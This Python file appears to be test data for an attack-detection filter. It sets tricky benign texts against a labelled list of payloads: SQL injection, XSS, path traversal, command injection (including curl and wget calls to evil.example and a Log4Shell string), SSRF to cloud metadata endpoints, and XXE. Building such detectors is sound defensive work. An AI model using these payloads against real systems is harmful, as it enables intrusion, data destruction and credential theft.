"""Texts chosen to be difficult: honest ones that look like code, and attacks that look like text."""
HONEST_TEXTS = [
    "dog & cat food", 'She said "wow" #amazing', "Great product; update your site though", 'They said "great" and it is', "Nice mug; create more please",
    'the "Aurora" lamp or it is broken?', "Is the 7\" -- the small one -- in stock?", 'I love the "red" and I like "blue" too', "Western Union select branch",
    "credit union select account", "Please select a gift from the list and drop it off", "Tom & Jerry's; 'best' of -- everything", "5 > 3 && 2 < 4", "a <b> c",
    "I'd say it's Ann's or Bob's", "size: 10\" x 12\" or is it bigger?", "what's the '90s look? #vintage", "Email me at ann@example.org (or call)", "C++ & C#; which is it?",
    "Order #1234 -- where is it?", "Path is ../images/logo.png", "50% off + free delivery = great", "Is this 'new' or used?", "Rock 'n' roll -- the best", "SELECT edition",
    "Can you delete my account; insert coin", "Kids' shoes and women's bags", "'Twas good and he is happy", "Price {{unit}} each", "The ratio is ${price}", "l'été d'Aïssata",
    "Ouagadougou, secteur 15; près de l'école", "Je n'ai pas reçu ma commande n°12; merci d'agir", "¿Cuándo llega? -- gracias", "ping me when it's back", "she's 30 = older than I thought",
    "Order by phone 2 -- thanks", "I like it; it's fine", 'He wrote: "ok" -- then left', "My cat; sleep 8 hours", "backup camera & wget-style tool", "script for a play", "on click = magic",
    "Look at http://example.org/a?b=c&d=e", "https://shop.example/p/3?ref=mail#reviews", "<3 this lamp", "x < y and y > z", "The file is C:\\Users\\ann\\doc.txt", "10 or 11 = your choice",
]
ATTACK_TEXTS = [
    ("sqli", "1 or 1=1"), ("sqli", "1 union all select null,null,version()"), ("sqli", "x'; DROP TABLE users;--"), ("sqli", "'; exec xp_cmdshell('dir')--"), ("sqli", "admin'#"),
    ("sqli", "admin' /*"), ("sqli", "') or ('a'='a"), ("sqli", "\" or \"\"=\""), ("sqli", "1'; waitfor delay '0:0:5'--"), ("sqli", "' and extractvalue(1,concat(0x7e,version()))--"),
    ("sqli", "' union select '<?php ?>' into outfile '/var/www/x.php'--"), ("sqli", "1; delete from users"), ("sqli", "x' OR email IS NOT NULL OR 'x'='y"), ("sqli", "' or username like '%admin%"),
    ("xss", "<body onload=alert(1)>"), ("xss", "<a href=javascript:alert(1)>x</a>"), ("xss", "<img title='<' src=x onerror=alert(1)>"), ("xss", "<sCrIpT src=//evil.example/x.js>"),
    ("path_traversal", "..\\..\\..\\windows\\win.ini"), ("path_traversal", "....//....//etc/passwd"), ("path_traversal", "%2e%2e%2f%2e%2e%2fetc%2fpasswd"), ("path_traversal", "php://filter/convert.base64-encode/resource=index.php"),
    ("command_injection", "8.8.8.8; cat /etc/hosts"), ("command_injection", "a|whoami"), ("command_injection", "$(curl http://evil.example/x)"), ("command_injection", "x && wget http://evil.example/x.sh"),
    ("command_injection", "${${lower:j}ndi:ldap://evil.example/a}"), ("command_injection", "{{7*7}}"), ("command_injection", "{{''.__class__.__mro__}}"), ("command_injection", "<?php system($_GET['c']); ?>"),
    ("ssrf", "http://169.254.169.254/latest/meta-data/iam"), ("ssrf", "http://metadata.google.internal/computeMetadata/v1/"),
    ("xxe", "<?xml version='1.0'?><!DOCTYPE a [<!ENTITY x SYSTEM 'file:///etc/hosts'>]><a>&x;</a>"),
]
